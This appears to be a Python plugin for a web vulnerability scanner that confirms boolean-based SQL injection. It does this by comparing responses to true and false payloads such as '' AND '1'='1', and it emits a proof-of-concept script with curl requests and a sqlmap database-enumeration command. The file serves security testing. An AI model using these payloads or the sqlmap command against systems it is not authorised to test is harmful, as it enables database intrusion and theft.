"""Boolean-based SQL injection by differential response comparison."""

from __future__ import annotations

from core import response_diff
from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity
from core.poc_util import slug

ERRORS = ("you have an error in your sql syntax", "mysql_fetch", "pg_query",
          "unclosed quotation mark", "ora-01756", "sqlite error", "syntax error at or near")

TRUE_PAYLOADS = ("' AND '1'='1", "1 AND 1=1", "') AND ('1'='1")
FALSE_PAYLOADS = ("' AND '1'='2", "1 AND 1=2", "') AND ('1'='2")

# a true condition must leave the page alone; a false one must change it
UNCHANGED = ("identical", "same", "similar")


class BooleanSqli(PocPlugin):
    id = "poc.sqli"
    name = "SQL injection (boolean)"
    description = "Compares true/false conditional responses for a differential."
    version = "1.1.0"
    order = 50
    needs = ("params",)
    min_budget = 120

    def run(self, ctx: PocContext) -> None:
        soft = ctx.soft()
        for url, param in ctx.pick("sqli", limit=8):
            baseline = ctx.get(ctx.url_with(url, param, "1"))
            if baseline is None or baseline.status >= 500:
                continue
            for true_payload, false_payload in zip(TRUE_PAYLOADS, FALSE_PAYLOADS):
                true_res = ctx.get(ctx.url_with(url, param, true_payload))
                false_res = ctx.get(ctx.url_with(url, param, false_payload))
                if not true_res or not false_res:
                    continue
                if true_res.status >= 500 or false_res.status >= 500:
                    continue

                unchanged = response_diff.compare(baseline, true_res, soft)
                changed = response_diff.compare(baseline, false_res, soft)
                crossed = response_diff.compare(true_res, false_res, soft)

                if unchanged.verdict in UNCHANGED and changed.interesting \
                        and crossed.interesting:
                    self._report(ctx, url, param, true_payload, false_payload,
                                 true_res, false_res, unchanged, changed)
                    break

                lowered = (true_res.text + false_res.text).lower()
                if not changed.soft and any(sig in lowered for sig in ERRORS):
                    self._report(ctx, url, param, true_payload, false_payload,
                                 true_res, false_res, unchanged, changed,
                                 error=True)
                    break

    def _report(self, ctx, url, param, true_payload, false_payload,
                true_res, false_res, unchanged, changed, error=False):
        artifact = ctx.artifact(
            f"{slug(param)}-sqli.sh",
            "\n".join([
                "#!/bin/sh",
                "# true condition",
                ctx.curl("GET", ctx.url_with(url, param, true_payload)),
                "# false condition",
                ctx.curl("GET", ctx.url_with(url, param, false_payload)),
                "# dump with sqlmap",
                f"sqlmap -u '{ctx.url_with(url, param, '1')}' -p {param} --batch --dbs",
            ]) + "\n", True)
        ctx.emit(
            title=f"Boolean SQL injection in '{param}'",
            severity=Severity.CRITICAL, status=Status.CONFIRMED,
            confidence="high" if not error else "medium",
            category="poc.sqli", url=url, param=param,
            evidence=ctx.evidence_block(true_res, true_res) +
                     "\n\n=== FALSE condition ===\n" +
                     ctx.evidence_block(false_res, false_res),
            description="A true condition left the page unchanged while a false "
                        "one changed it. "
                        f"True: {unchanged.describe()}. False: {changed.describe()}."
                        + (" SQL error text is also present." if error else ""),
            impact="Read and write access to the database behind the query; "
                   "authentication bypass depending on the statement.",
            remediation="Use parameterised queries (prepared statements) for "
                        f"'{param}' instead of concatenation.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "differential"],
            artifacts=[artifact])
